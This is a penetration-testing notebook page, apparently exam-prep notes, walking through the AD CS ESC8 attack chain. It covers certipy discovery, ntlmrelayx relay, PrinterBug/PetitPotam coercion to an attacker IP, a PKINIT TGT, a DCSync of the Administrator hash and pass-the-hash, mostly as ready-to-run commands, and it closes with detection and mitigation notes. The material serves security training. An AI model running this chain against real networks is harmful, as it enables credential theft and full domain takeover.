# Pass the Certificate (AD CS & ESC8)
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** Active Directory Certificate Services (AD CS) has HTTP web enrollment enabled, and you have domain credentials to coerce NTLM authentication.
>
> **FLOW:** COERCE AUTH (PrinterBug) → RELAY TO ADCS (`ntlmrelayx`) → EXTRACT PFX → REQUEST TGT (PKINIT) → DCSYNC → PTH
>
> **PRIMARY CHECKS:** `certipy find`, `ntlmrelayx --adcs`, `gettgtpkinit.py`, `impacket-secretsdump -k`
>
> **GOAL:** Obtain a machine account certificate via ESC8 NTLM relay, convert it to a Kerberos TGT via PKINIT, and leverage the machine account's default replication rights to DCSync the entire domain.

---

## 🎯 OBJECTIVE

Exploit AD CS misconfigurations (specifically ESC8) to relay coerced machine account NTLM authentication to the HTTP enrollment endpoint. This yields a valid X.509 certificate, which is then used via the PKINIT extension to request a Kerberos TGT. Because machine accounts possess DCSync rights by default, this TGT allows full domain compromise without ever needing a plaintext password or NTLM hash of a privileged user.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Enumerate AD CS for vulnerable templates and ESC8 (Certipy)
certipy find -u username@domain.local -p 'Password123' -dc-ip 172.16.5.5 -vulnerable -stdout

# Look for:
# "Web Enrollment: Enabled" (HTTP)
# "ESC8: Vulnerable"
```

## Manual

### HTTP Endpoint Verification
```bash
# Check if the CA server has HTTP web enrollment exposed (Unencrypted)
curl -k -I http://<CA_SERVER_IP>/certsrv/
# Look for: HTTP 401 Unauthorized or 200 OK with "Active Directory Certificate Services"
```

> [!CHECK]  
> **Look for:**
> - AD CS server with port 80 (HTTP) open for `/certsrv/`.
> - Domain credentials with the ability to trigger NTLM authentication (e.g., via Print Spooler or PetitPotam).
> - A certificate template that allows machine enrollment (e.g., `KerberosAuthentication` or `Machine`).

---

# 🧭 02 — DECISION TREE

```text
                     AD CS / ESC8 IDENTIFIED
                          │
                          ▼
                 Is HTTP Web Enrollment Enabled?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Setup ntlmrelayx  Check for ESC1/ESC6
              targeting /certsrv/ (Certificate Theft)
                    │
                    ▼
              Coerce DC Auth (PrinterBug/PetitPotam)
                    │
                    ▼
              Relay Succeeds & PFX Generated?
                    │           │
                   YES          NO (OpenSSL Error)
                    │           │
                    ▼           ▼
              PKINIT TGT      Apply pyOpenSSL Fix
              Request         & Retry Relay
                    │
                    ▼
              DCSync via Machine Account
                    │
                    ▼
              Pass the Hash (Administrator)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — ESC8 NTLM Relay (The Core Attack)

> [!WHEN]  
> You have identified an HTTP ADCS endpoint and have credentials to coerce the Domain Controller's machine account to authenticate to you.

### EXPLOIT
**Terminal 1: Start the Relay**
```bash
# Relay incoming NTLM auth to the ADCS HTTP endpoint
sudo impacket-ntlmrelayx -t http://<CA_SERVER_IP>/certsrv/certfnsh.asp \
    --adcs -smb2support --template KerberosAuthentication
```

**Terminal 2: Coerce Authentication**
```bash
# Force the DC to authenticate to your attacker IP via the Printer Bug
python3 printerbug.py DOMAIN.LOCAL/username:"Password123"@172.16.5.5 172.16.5.200

# Alternative: PetitPotam (if Print Spooler is disabled)
python3 PetitPotam.py 172.16.5.200 172.16.5.5 -u username -p 'Password123'
```

> [!WARNING]  
> **The Kali OpenSSL Bug:** If `ntlmrelayx` hangs at `[*] Getting certificate...` or throws `AttributeError: module 'OpenSSL.crypto' has no attribute 'PKCS12'`, the certificate was issued but **failed to save as a PFX**. You MUST apply the OpenSSL fix below before retrying.

### EMERGENCY FIX: OpenSSL PKCS12 Error
```bash
# Downgrade pyOpenSSL to a compatible version (Fixes Kali/Ubuntu breaks)
sudo pip3 install pyOpenSSL==22.1.0 --break-system-packages --force-reinstall

# Verify the fix
python3 -c "import OpenSSL.crypto; print('PKCS12' in dir(OpenSSL.crypto))"
# Must return: True
```

---

## Attack Vector 2 — PKINIT TGT Generation

> [!WHEN]  
> You have successfully generated the `DC01$.pfx` file and need to convert it into a Kerberos TGT.

### EXPLOIT
```bash
# 1. Clone and setup PKINITtools
git clone https://github.com/dirkjanm/PKINITtools.git && cd PKINITtools
python3 -m venv .venv && source .venv/bin/activate
pip3 install -r requirements.txt

# Fix oscrypto compatibility (Critical for modern Python)
pip3 install -I git+https://github.com/wbond/oscrypto.git

# 2. Request TGT using the machine certificate
python3 gettgtpkinit.py -cert-pfx ../DC01\$.pfx -dc-ip 172.16.5.5 'domain.local/dc01$' /tmp/dc.ccache

# 3. Export the ticket to your environment
export KRB5CCNAME=/tmp/dc.ccache

# 4. Verify the TGT
klist
```

---

## Attack Vector 3 — DCSync via Machine Account

> [!WHEN]  
> You have a valid TGT for the Domain Controller's machine account (`DC01$`). Machine accounts have default replication rights (DCSync).

### EXPLOIT
```bash
# DCSync the Administrator hash using Kerberos authentication (-k -no-pass)
impacket-secretsdump -k -no-pass -dc-ip 172.16.5.5 -just-dc-user Administrator \
    'DOMAIN.LOCAL/DC01$'@DC01.DOMAIN.LOCAL

# Expected Output:
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b576acbe6bcfda7294d6bd18041b8fe:::
```

### NEXT
Use the extracted Administrator NTLM hash to Pass the Hash via `evil-winrm` or `impacket-psexec`.

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# 1. Verify PFX Generation
ls -la DC01*.pfx
# Expected: ~2-3KB file created at the time of the relay.

# 2. Verify TGT Cache
klist
# Expected: Ticket for dc01$@DOMAIN.LOCAL

# 3. Verify DCSync
echo "<EXTRACTED_NTLM_HASH>" | wc -c
# Expected: 33 characters (32 hex + newline)
```

> [!SUCCESS]  
> You have successfully chained an NTLM relay into a Kerberos TGT, leveraged machine account privileges to dump the domain, and obtained the Administrator hash.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Certificates have long lifespans (often 1 year+). If the client does not revoke it, the PFX remains a persistent backdoor.

### Action
```bash
# 1. Delete local PFX and ccache files
rm DC01\$.pfx /tmp/dc.ccache

# 2. (If scoped) Revoke the certificate via ADCS Management Console
# or via Certipy:
certipy cert -u username@domain.local -p 'Password' -ca <CA_NAME> -revoke <CERT_SERIAL>
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PASS THE CERTIFICATE (ESC8)
│
├── 1. Recon: certipy find (Look for ESC8 / HTTP Enrollment)
├── 2. Fix Env: pip3 install pyOpenSSL==22.1.0 (Prevent PFX save failure)
├── 3. Relay: ntlmrelayx --adcs -t http://CA/certsrv/certfnsh.asp
├── 4. Coerce: printerbug.py / PetitPotam.py → Force DC to auth to Attacker
├── 5. Convert: gettgtpkinit.py -cert-pfx DC01$.pfx → /tmp/dc.ccache
├── 6. DCSync: secretsdump -k -no-pass 'DOMAIN/DC01$'@DC → Get Admin Hash
└── 7. PTH: evil-winrm -i DC -u Administrator -H <HASH>
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Find ESC8 | `certipy find -u user@dom -p pass -dc-ip IP -vulnerable` |
| Fix OpenSSL Bug | `sudo pip3 install pyOpenSSL==22.1.0 --break-system-packages --force-reinstall` |
| Start Relay | `sudo impacket-ntlmrelayx -t http://CA/certsrv/certfnsh.asp --adcs -smb2support --template KerberosAuthentication` |
| Coerce Auth | `python3 printerbug.py DOM/user:pass@DC_IP ATTACKER_IP` |
| Fix oscrypto | `pip3 install -I git+https://github.com/wbond/oscrypto.git` |
| Get TGT (PKINIT) | `python3 gettgtpkinit.py -cert-pfx DC01\$.pfx -dc-ip IP 'dom/dc01$' /tmp/dc.ccache` |
| Export TGT | `export KRB5CCNAME=/tmp/dc.ccache` |
| DCSync (Kerberos) | `impacket-secretsdump -k -no-pass -dc-ip IP 'DOM/DC01$'@DC -just-dc-user Administrator` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| ESC8 (HTTP Relay) | Event ID 4886/4887 (Cert Request) from unusual IP; NTLM relay logs | **Disable HTTP enrollment.** Enforce HTTPS only. Enable Extended Protection for Authentication (EPA) on IIS. |
| NTLM Coercion | Event ID 4624 (Logon Type 3) from DC to Attacker IP | Block outbound SMB/RPC from DCs to workstations; Disable Print Spooler on DCs. |
| Machine DCSync | Event ID 4662 (Replication access) by a machine account | Monitor for DCSync operations; restrict `Replicating Directory Changes` rights to only the actual DCs. |
| PKINIT Abuse | Event ID 4768 (TGT Request) using Certificate Authentication | Monitor for PKINIT TGT requests from machine accounts outside of normal boot sequences. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Machine accounts are Domain Admins in disguise when AD CS is misconfigured.** ESC8 turns a simple NTLM relay into a full domain takeover because machine accounts inherently possess DCSync rights. The biggest hurdle in modern penetration testing is the **Kali OpenSSL bug**, which silently fails to save the PFX file to disk while reporting success. Always downgrade `pyOpenSSL` to `22.1.0` before running `ntlmrelayx --adcs`, or you will lose hours debugging a "broken" relay.

> [!TLDR]  
> **1. Fix OpenSSL → 2. Relay to HTTP ADCS → 3. Coerce DC → 4. Get PFX → 5. PKINIT TGT → 6. DCSync Admin → 7. PTH.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

